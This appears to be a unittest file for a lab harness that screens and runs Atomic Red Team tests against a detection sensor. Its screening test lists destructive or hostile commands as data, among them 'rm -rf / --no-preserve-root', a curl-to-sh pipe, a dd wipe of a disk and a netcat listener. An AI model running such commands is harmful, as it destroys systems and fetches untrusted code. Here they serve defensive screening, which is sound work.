"""Atomic Red Team selector, allow-list and runner scripts (13 Dec 2026): offline, nothing is executed."""
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import unittest

ROOT = Path(__file__).resolve().parent
sys.path.insert(0, str(ROOT / "scripts" / "lab"))
import atomic_select as A
import atomic_run as R

YAML = '''attack_technique: T9999
display_name: "Fixture: with colon"
atomic_tests:
- name: Plain read
  auto_generated_guid: 00000000-0000-0000-0000-000000000001
  description: |
    A block scalar.

    With a blank line.
  supported_platforms:
  - linux
  - macos
  input_arguments:
    out_file:
      description: where
      type: path
      default: /tmp/out.txt
    word:
      description: w
      type: string
      default: hello
  executor:
    command: |
      echo #{word} > #{out_file}
      cat ~/.hidden
    cleanup_command: |
      rm -f #{out_file}
    name: sh
- name: Needs root
  auto_generated_guid: 00000000-0000-0000-0000-000000000002
  supported_platforms: [linux]
  executor:
    command: id
    name: bash
    elevation_required: true
- name: Windows only
  auto_generated_guid: 00000000-0000-0000-0000-000000000003
  supported_platforms:
  - windows
  executor:
    command: whoami
    name: command_prompt
- name: With a dependency
  auto_generated_guid: 00000000-0000-0000-0000-000000000004
  supported_platforms:
  - linux
  dependency_executor_name: sh
  dependencies:
  - description:
      the tool must exist
    prereq_command: which tool
    get_prereq_command: curl -o tool http://example.test/tool
  executor:
    command: tool
    name: sh
'''


def make(command, executor="sh", **extra):
    test = {"technique": "T0", "index": 1, "name": "t", "guid": "g", "platforms": ["linux"], "executor": executor,
            "elevation_required": False, "command": command, "cleanup": "", "arguments": {}, "dependencies": []}
    test.update(extra)
    return test


class MiniYamlTests(unittest.TestCase):
    def test_parses_the_shapes_the_atomics_use(self):
        doc = A.load_yaml_minimal(YAML)
        self.assertEqual(doc["attack_technique"], "T9999")
        self.assertEqual(doc["display_name"], "Fixture: with colon")
        first, root, win, dep = doc["atomic_tests"]
        self.assertEqual(first["description"], "A block scalar.\n\nWith a blank line.\n")
        self.assertEqual(first["supported_platforms"], ["linux", "macos"])
        self.assertEqual(first["executor"]["command"], "echo #{word} > #{out_file}\ncat ~/.hidden\n")
        self.assertEqual(first["input_arguments"]["word"]["default"], "hello")
        self.assertIs(root["executor"]["elevation_required"], True)
        self.assertEqual(root["supported_platforms"], ["linux"])
        self.assertEqual(dep["dependencies"][0]["description"], "the tool must exist")

    def test_agrees_with_pyyaml_when_it_is_installed(self):
        try:
            import yaml
        except ImportError:
            self.skipTest("PyYAML not installed here")
        self.assertEqual(A.load_yaml_minimal(YAML), yaml.safe_load(YAML))

    def test_trailing_spaces_in_a_block_scalar_are_kept(self):
        doc = A.load_yaml_minimal("k:\n  c: |\n    a \n    b\n")
        self.assertEqual(doc["k"]["c"], "a \nb\n")


class ScreenTests(unittest.TestCase):
    def load_fixture(self):
        import tempfile
        with tempfile.TemporaryDirectory() as folder:
            (Path(folder) / "T9999").mkdir()
            (Path(folder) / "T9999" / "T9999.yaml").write_text(YAML, encoding="utf-8")
            tests, problems = A.read_tests(folder)
        self.assertEqual(problems, [])
        return {t["name"]: t for t in tests}

    def test_fixture_is_classified(self):
        tests = self.load_fixture()
        reasons, command, cleanup = A.screen(tests["Plain read"])
        self.assertEqual(reasons, [])
        self.assertIn("echo hello > $ATOMIC_WORK/out.txt", command)       # default resolved, /tmp redirected
        self.assertIn("cat $HOME/.hidden", command)                         # ~ means the private home
        self.assertEqual(cleanup.strip(), "rm -f $ATOMIC_WORK/out.txt")
        self.assertIn("elevation_required", A.screen(tests["Needs root"])[0])
        self.assertEqual(A.screen(tests["Windows only"])[0], ["platform_not_linux"])
        self.assertIn("has_dependencies", A.screen(tests["With a dependency"])[0])

    def test_survey_counts_each_linux_test_once(self):
        tests = list(self.load_fixture().values())
        counts, rows = A.survey(tests)
        self.assertEqual((counts["tests_total"], counts["linux_tests"], counts["survivors"]), (4, 3, 1))
        self.assertEqual(sum(counts["by_primary_exclusion"].values()) + counts["survivors"], counts["linux_tests"])

    def test_dangerous_commands_are_screened_out(self):
        bad = ["rm -rf / --no-preserve-root", "rm -rf /etc", "rm /var/log/syslog", "curl http://example.test/x | sh", "wget https://x/y",
               "pip install requests", "sudo id", "shred -u /etc/hostname", "dd if=/dev/zero of=/dev/sda", "chattr +i /etc/passwd",
               "crontab -r", "echo x >> ~/.bashrc", "echo x > /etc/hosts", "systemctl stop ssh", "iptables -F", "pkill sshd", "useradd bob",
               "userdel bob", "mkfs.ext4 /dev/sdb", "nc -l 4444", "echo x > /usr/local/bin/y", "git clone https://github.com/x/y"]
        for command in bad:
            self.assertTrue(A.screen(make(command))[0], command)
        for command in ["id", "cat /etc/passwd", "uname -a", "echo hi > $ATOMIC_WORK/x && rm $ATOMIC_WORK/x", "rm -rf $HOME/.x"]:
            self.assertEqual(A.screen(make(command))[0], [], command)

    def test_unresolved_argument_and_manual_executor(self):
        self.assertIn("unresolved_input_argument", A.screen(make("echo #{nothing}"))[0])
        self.assertIn("manual_or_non_shell_executor", A.screen(make("x", executor="manual"))[0])

    def test_a_waiver_covers_only_the_keyword_screen(self):
        self.assertEqual(A.screen(make("trap 'echo x' EXIT"), waive=["destructive_or_system_change"])[0], [])
        self.assertTrue(A.screen(make("curl http://x"), waive=["destructive_or_system_change"])[0])
        self.assertTrue(A.screen(make("id", elevation_required=True), waive=["destructive_or_system_change"])[0])
        self.assertTrue(A.screen(make("id", dependencies=[{"x": 1}]), waive=["destructive_or_system_change"])[0])


class AllowlistTests(unittest.TestCase):
    def setUp(self):
        self.allow = A.load_allowlist()

    def test_entries_are_complete_unique_and_waive_only_the_keyword_screen(self):
        guids = [e["guid"] for e in self.allow]
        self.assertEqual(len(guids), len(set(guids)))
        self.assertGreaterEqual(len(guids), 30)
        for e in self.allow:
            self.assertRegex(e["guid"], r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$")
            self.assertRegex(e["sha256"], r"^[0-9a-f]{64}$")
            self.assertTrue(e["reason"].strip())
            self.assertLessEqual(set(e.get("waive", [])), {"destructive_or_system_change"})
            self.assertLessEqual(e.get("timeout_s", 30), 60)
            for word in ("sudo", "curl", "wget", "http"):
                self.assertNotIn(word, e.get("setup", ""))

    def test_every_entry_resolves_against_a_real_checkout_when_there_is_one(self):
        path = Path(os.environ.get("LINXAI_ATOMICS") or Path.home() / "linxai-lab" / "atomic-red-team" / "atomics")
        if not path.is_dir():
            self.skipTest("no atomics checkout here (set LINXAI_ATOMICS to atomics/); lab VM only")
        tests, problems = A.read_tests(path)
        self.assertEqual(problems, [])
        plan, dropped = A.build_plan(tests, self.allow)
        # a dropped entry means upstream changed after the review: it is never run; this test only reports it
        if dropped:
            self.skipTest("allow-list entries dropped for this checkout: " + json.dumps(dropped)[:300])
        self.assertEqual(len(plan), len(self.allow))


class RunnerTests(unittest.TestCase):
    def test_only_an_attributable_incident_counts(self):
        window = [{"id": "a", "rule": "r1", "evidence": {"pid": 111}, "lineage": {"chain": []}, "created": 5},
                  {"id": "b", "rule": "r2", "evidence": {"pid": 999, "target": {"path": "/tmp/linxai-atomic.abc/x"}}, "created": 6},
                  {"id": "c", "rule": "r3", "evidence": {"pid": 777}, "lineage": {"chain": [{"pid": 1}]}, "created": 7}]

        def attributed(incident, pids, marker, ports, started):
            evidence = incident.get("evidence") or {}
            return evidence.get("pid") in pids or marker in str((evidence.get("target") or {}).get("path", ""))
        mine, other = R.split_window(window, attributed, {111}, "linxai-atomic.abc", 0)
        self.assertEqual([r["id"] for r in mine], ["a", "b"])
        self.assertEqual([o["rule"] for o in other], ["r3"])
        # signals that name this test only: a child of the shell it started, or its directory in the command line
        extra = [{"id": "d", "rule": "r4", "evidence": {"pid": 5, "ppid": 111}, "created": 8},
                 {"id": "e", "rule": "r5", "evidence": {"pid": 6, "ppid": 1, "cmdline": {"args": ["rm", "/tmp/linxai-atomic.abc/home/.bash_history"]}}, "created": 9},
                 {"id": "f", "rule": "r6", "evidence": {"pid": 7, "ppid": 1, "cmdline": {"args": ["rm", "/tmp/linxai-atomic.other/x"]}}, "created": 9},
                 {"id": "g", "rule": "r7", "evidence": {"pid": 111}, "created": -1}]
        mine, other = R.split_window(window + extra, attributed, {111}, "linxai-atomic.abc", 0)
        self.assertEqual([r["id"] for r in mine], ["a", "b", "d", "e"])       # f belongs to another run; g is older than the test
        self.assertEqual([o["id"] for o in other], ["c", "f", "g"])
        none, everything = R.split_window(window, attributed, {5}, "nothing", 0)
        self.assertEqual(none, [])
        self.assertEqual(len(everything), 3)

    def test_markdown_table_states_detected_and_not_detected(self):
        report = {"meta": {"atomics_commit": "abc", "started_iso": "now", "kernel": "k"},
                  "summary": {"executed": 2, "detected": 1, "not_detected": 1, "not_executed": 0, "allowlist": 2, "unattributed_incidents": 3},
                  "results": [{"technique": "T1", "name": "a|b", "executed": True, "exit_code": 0, "detected": True, "rules": ["rule_x"]},
                              {"technique": "T2", "name": "c", "executed": True, "exit_code": 1, "detected": False, "rules": []}]}
        text = R.markdown(report)
        self.assertIn("| T1 | a\\|b | y | 0 | DETECTED | rule_x |", text)
        self.assertIn("| T2 | c | y | 1 | not detected | - |", text)

    def test_commands_run_in_the_private_directory_with_a_private_home(self):
        env = R.environment("/tmp/linxai-atomic.x")
        self.assertEqual((env["HOME"], env["TMPDIR"], env["ATOMIC_WORK"]), ("/tmp/linxai-atomic.x/home",) + ("/tmp/linxai-atomic.x",) * 2)
        self.assertNotIn("SSH_AUTH_SOCK", env)
        self.assertEqual(R.argv_for({"executor": "bash"}, "x")[0], "/bin/bash")
        self.assertEqual(R.argv_for({"executor": "sh"}, "x")[0], "/bin/sh")


class ScriptTests(unittest.TestCase):
    def read(self, name):
        return (ROOT / "scripts" / "lab" / "vm" / name).read_text(encoding="utf-8")

    def test_atomic_run_refuses_without_sensor_and_monitor_and_uses_no_privilege(self):
        text = self.read("atomic-run.sh")
        self.assertIn("systemctl is-active --quiet linxai-sensor", text)
        self.assertIn("systemctl --user is-active --quiet linxai-monitor-lab", text)
        self.assertIn('[ "$(id -u)" != 0 ]', text)
        code = "\n".join(line for line in text.splitlines() if not line.lstrip().startswith("#"))
        for word in ("sudo", "pkexec", "curl", "wget", "pkill", "apt"):
            self.assertNotIn(word, code)

    def test_resume_script_refuses_without_sensor_and_starts_the_two_persistent_user_units(self):
        text = self.read("resume-after-root.sh")
        self.assertIn("systemctl is-active --quiet linxai-sensor", text)
        self.assertNotIn("systemd-run", "\n".join(line for line in text.splitlines() if not line.lstrip().startswith("#")))
        self.assertIn('systemctl --user start "$u"', text)
        for unit in ("linxai-monitor-lab", "linxai-agent-lab"):
            self.assertIn(unit, text)
            body = (ROOT / "scripts" / "lab" / "vm" / "units" / f"{unit}.service").read_text(encoding="utf-8")
            self.assertIn("WorkingDirectory=%h/linxai-lab/0a0b459-user/src", body)
            self.assertIn("Restart=on-failure", body)
            self.assertIn("WantedBy=default.target", body)
        monitor = (ROOT / "scripts" / "lab" / "vm" / "units" / "linxai-monitor-lab.service").read_text(encoding="utf-8")
        agent = (ROOT / "scripts" / "lab" / "vm" / "units" / "linxai-agent-lab.service").read_text(encoding="utf-8")
        self.assertIn("ExecStart=%h/linxai-lab/0a0b459-user/src/.venv/bin/python -B -m security.monitor\n", monitor)
        self.assertIn("ExecStart=%h/linxai-lab/0a0b459-user/src/.venv/bin/python -B -m operations.agent --workspace %h/linxai-ws\n", agent)
        self.assertLess(text.index("linxai-sensor"), text.index("systemctl --user start"))
        code = "\n".join(line for line in text.splitlines() if not line.lstrip().startswith("#"))
        for word in ("sudo", "pkexec", "pkill", "kill "):
            self.assertNotIn(word, code)

    def test_scripts_parse_with_bash(self):
        bash = shutil.which("bash")
        if not bash:
            self.skipTest("no bash")
        for name in ("atomic-run.sh", "resume-after-root.sh"):
            done = subprocess.run([bash, "-n", str(ROOT / "scripts" / "lab" / "vm" / name)], capture_output=True, text=True)
            self.assertEqual(done.returncode, 0, done.stderr)


if __name__ == "__main__":
    unittest.main()
